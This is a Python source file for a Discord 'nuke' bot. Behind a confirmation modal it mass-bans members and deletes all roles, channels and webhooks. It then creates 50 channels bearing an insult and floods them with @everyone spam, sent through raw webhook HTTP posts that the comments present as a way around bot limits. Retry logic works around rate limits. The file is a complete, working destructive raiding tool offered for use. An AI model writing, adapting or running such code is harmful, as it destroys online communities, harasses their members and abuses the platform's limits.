import os
import asyncio
import time
import aiohttp
from collections import defaultdict
import discord
from discord import app_commands
from discord.ext import commands

class GhostGuard:
    def __init__(self, per_route: int = 5):
        self.per_route = per_route
        self._locks: dict[str, asyncio.Semaphore] = defaultdict(lambda: asyncio.Semaphore(per_route))
        self._global_until = 0.0
        self._glock = asyncio.Lock()

    async def _wait_global(self):
        async with self._glock:
            now = time.monotonic()
            if self._global_until > now:
                await asyncio.sleep(self._global_until - now)

    async def trip_global(self, seconds: float):
        async with self._glock:
            self._global_until = max(self._global_until, time.monotonic() + seconds)

    async def run(self, route: str, coro_factory, *, retries: int = 6):
        sem = self._locks[route]
        for attempt in range(retries):
            await self._wait_global()
            async with sem:
                try:
                    return await coro_factory()
                except discord.HTTPException as e:
                    if e.status == 429:
                        retry_after = getattr(e, "retry_after", None) or 1.0
                        if getattr(e, "is_global", False):
                            await self.trip_global(retry_after)
                        await asyncio.sleep(retry_after + 0.1 * attempt)
                        continue
                    if e.status in (500, 502, 503, 504):
                        await asyncio.sleep(0.5 * (attempt + 1))
                        continue
                    raise
                except (discord.Forbidden, discord.NotFound):
                    raise
        raise RuntimeError(f"route {route} exhausted retries")

GUARD = GhostGuard(per_route=5)

DEFAULT_SPAM = """|| @everyone @here || 
⢠⣤⣤⠀⠀⠀⠀⠀⢠⣤⣤⠀⠀⢠⣤⣤⣤⣤⣤⣤⣤⣀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⠰⣿⣿⡟⠛⠛⠛⢿⣿⣷⡄⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⠸⣿⣿⡇⠀⠀⠀⠀⣿⣿⣧⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⠀⠀⠀⠀⠀⢸⣿⣿⠀⠀⢘⣿⣿⡇⠀⠀⣀⣠⣿⣿⡇⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⢸⣿⣿⡄⠀⠀⠀⠀⣼⣿⡿⠀⠀⢨⣿⣿⣿⣿⣿⣿⣿⡿⠋⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⢻⣿⣿⣦⣤⣤⣾⣿⣿⠃⠀⠀⠰⣿⣿⡇⠀⠀⠙⣿⣿⣦⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠉⠛⠛⠿⣟⣛⣋⠀⠀⠀⠀⠘⠛⠛⠃⠀⠀⠀⠈⠛⠛⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀
⠀⠀⠀⢀⣤⣶⣿⣿⣿⣶⣶⣤⡀⠀⠀⠀⠀⠀⣰⣶⣶⣦⠀⠀⠀⠀⠐⣶⣶⣆⠀⠀⠀⠀⢠⣶⣶⠆
⠀⠀⣴⣿⣿⠟⠉⠉⠉⠉⠻⠟⠁⠀⠀⠀⠀⣰⣿⡿⢿⣿⣆⠀⠀⠀⠀⠘⢿⣿⣦⠀⠀⣠⣿⣿⠃⠀
⠀⢸⣿⣿⠃⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⠀⢰⣿⣿⠃⠈⣿⣿⡆⠀⠀⠀⠀⠈⢿⣿⣷⣰⣿⡿⠁⠀⠀
⠀⢸⣿⣿⡆⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⢠⣿⣿⣃⣀⣀⣸⣿⣿⡆⠀⠀⠀⠀⠀⠻⣿⣿⡟⠁⠀⠀⠀
⠀⠀⢻⣿⣿⡄⠀⠀⠀⠀⣿⣿⡇⠀⢠⣿⣿⣿⣿⣿⣿⣿⣿⣿⣿⡄⠀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀
⠀⠀⠈⠻⢿⣿⣿⣶⣾⣿⣿⡿⠇⠀⣼⣿⡟⠀⠀⠀⠀⠀⠀⢻⣿⣷⡀⠀⠀⠀⠀⣿⣿⡇⠀⠀⠀⠀
⠀⠀⠀⠀⠀⠈⠉⠉⠉⠉⠀⠀⠀⠈⠉⠉⠁⠀⠀⠀⠀⠀⠀⠈⠉⠉⠁⠀⠀⠀⠀⠉⠉⠁⠀⠀⠀⠀"""

class NukeModal(discord.ui.Modal, title="Confirm Nuke"):
    confirm = discord.ui.TextInput(label="Type YES", placeholder="YES", required=True, max_length=3)
    ban = discord.ui.TextInput(label="Ban members? (yes/no)", placeholder="yes", required=True, max_length=3)
    custom_msg = discord.ui.TextInput(
        label="Custom Spam Message (Optional)",
        placeholder="Leave blank for default ASCII spam",
        required=False,
        style=discord.TextStyle.paragraph,
        max_length=2000
    )

    def __init__(self, bot):
        super().__init__()
        self.bot = bot

    async def on_submit(self, interaction: discord.Interaction):
        if self.confirm.value.upper() != "YES":
            return await interaction.response.send_message("❌ Cancelled.", ephemeral=True)
        
        await interaction.response.defer()
        ban_enabled = self.ban.value.lower() == "yes"
        spam_text = self.custom_msg.value if self.custom_msg.value.strip() else DEFAULT_SPAM
        
        await self.bot.run_nuke(interaction, ban_enabled, spam_text)

class NukeStartView(discord.ui.View):
    def __init__(self, bot, author):
        super().__init__(timeout=60)
        self.bot = bot
        self.author = author

    async def interaction_check(self, interaction: discord.Interaction) -> bool:
        return interaction.user.id == self.author.id

    @discord.ui.button(label="Open Confirmation", style=discord.ButtonStyle.danger)
    async def open_form(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(NukeModal(self.bot))

class NukeBot(commands.Bot):
    def __init__(self):
        intents = discord.Intents.all()
        super().__init__(command_prefix="!", intents=intents)

    async def setup_hook(self):
        await self.tree.sync()

    async def on_ready(self):
        print(f"LOGGED IN AS {self.user}")

    async def run_nuke(self, interaction: discord.Interaction, ban_enabled: bool, spam_text: str):
        guild = interaction.guild
        author_id = interaction.user.id
        bot_id = self.user.id
        owner_id = guild.owner_id

        await interaction.channel.send(embed=discord.Embed(description="☢️ **NUKE INITIATED**", color=discord.Color.orange()))

        counts = {"banned": 0, "channels": 0, "roles": 0, "created": 0}
        errors = []

        # 1. BAN MEMBERS (Semaphore 15)
        if ban_enabled:
            targets = [m for m in list(guild.members) if m.id not in (bot_id, author_id, owner_id) and not m.bot]
            sem = asyncio.Semaphore(15)
            async def do_ban(m: discord.Member):
                async with sem:
                    try:
                        await GUARD.run(f"ban:{guild.id}", lambda: m.ban(reason="Nuked."))
                        counts["banned"] += 1
                    except Exception as e:
                        errors.append(str(e))
            await asyncio.gather(*(do_ban(m) for m in targets))

        # 2. DELETE WEBHOOKS
        try:
            hooks = await GUARD.run(f"webhooks:{guild.id}", lambda: guild.fetch_webhooks())
            async def kill_hook(wh):
                try:
                    await GUARD.run(f"hook:{wh.id}", lambda: wh.delete(reason="Nuked."))
                except: pass
            await asyncio.gather(*(kill_hook(w) for w in hooks))
        except: pass

        # 3. DELETE ROLES (Semaphore 10)
        roles = [r for r in guild.roles if not r.is_default() and not r.managed]
        sem_r = asyncio.Semaphore(10)
        async def kill_role(r):
            async with sem_r:
                try:
                    await GUARD.run(f"role:{guild.id}", lambda: r.delete(reason="Nuked."))
                    counts["roles"] += 1
                except: pass
        await asyncio.gather(*(kill_role(r) for r in roles))

        # 4. DELETE CHANNELS (Semaphore 10)
        channels = list(guild.channels)
        sem_c = asyncio.Semaphore(10)
        async def kill_channel(ch):
            async with sem_c:
                try:
                    await GUARD.run(f"channel:{ch.id}", lambda: ch.delete(reason="Nuked."))
                    counts["channels"] += 1
                except: pass
        await asyncio.gather(*(kill_channel(c) for c in channels))

        # 5. THE RAW HTTP WEBHOOK BYPASS
        async with aiohttp.ClientSession() as session:
            async def create_and_spam(_i: int):
                try:
                    # 1. Create Channel (with your custom name)
                    ch = await GUARD.run(f"create:{guild.id}", lambda: guild.create_text_channel(name="𝐅𝐔𝐂𝐊𝐄𝐃-𝐁𝐘-𝐋𝐄𝐌𝐎𝐍", reason="Nuked."))
                    
                    # 2. Create Webhook (with your custom name)
                    wh = await GUARD.run(f"wh_create:{ch.id}", lambda: ch.create_webhook(name="𝐘𝐎𝐔 𝐓𝐇𝐈𝐍𝐊 𝐘𝐎𝐔 𝐀𝐑𝐄 𝐒𝐀𝐅𝐄?"))
                    
                    # 3. RAW HTTP SPAM (Bypasses Bot Limits)
                    raw_url = f"https://discord.com/api/v10/webhooks/{wh.id}/{wh.token}?wait=false"
                    payload = {
                        "content": spam_text,
                        "allowed_mentions": {"parse": ["everyone", "here"]}
                    }
                    
                    # Fire 5 messages via raw HTTP
                    for _ in range(5):
                        try:
                            async with session.post(raw_url, json=payload) as resp:
                                if resp.status == 204:
                                    pass # Success
                        except:
                            pass
                    
                    counts["created"] += 1
                except Exception:
                    pass

            # Fire 50 channels in batches of 10
            for i in range(0, 50, 10):
                await asyncio.gather(*(create_and_spam(j) for j in range(i, i + 10)))
                await asyncio.sleep(1.0) # Short breath between batches

        # 6. REPORT
        embed = discord.Embed(
            title="☢️ COMPLETE",
            description=f"**banned:** {counts['banned']}\n**deleted:** {counts['channels']} ch · {counts['roles']} roles\n**created:** {counts['created']} channels\n**by:** {interaction.user.mention}",
            color=discord.Color.red()
        )
        if errors:
            embed.add_field(name="⚠️ errors", value="\n".join(errors[:3]), inline=False)
            
        target = next((c for c in guild.channels if isinstance(c, discord.TextChannel) and c.permissions_for(guild.me).send_messages), None)
        if target:
            try:
                await target.send(embed=embed)
            except: pass

bot = NukeBot()

@bot.tree.command(name="nuke", description="Nuke this server")
@app_commands.checks.has_permissions(administrator=True)
async def nuke_cmd(interaction: discord.Interaction):
    embed = discord.Embed(title="☢️ Nuke this server", description="Click to confirm.", color=discord.Color.red())
    view = NukeStartView(bot, interaction.user)
    await interaction.response.send_message(embed=embed, view=view, ephemeral=True)

if __name__ == "__main__":
    bot.run(os.environ["DISCORD_TOKEN"])
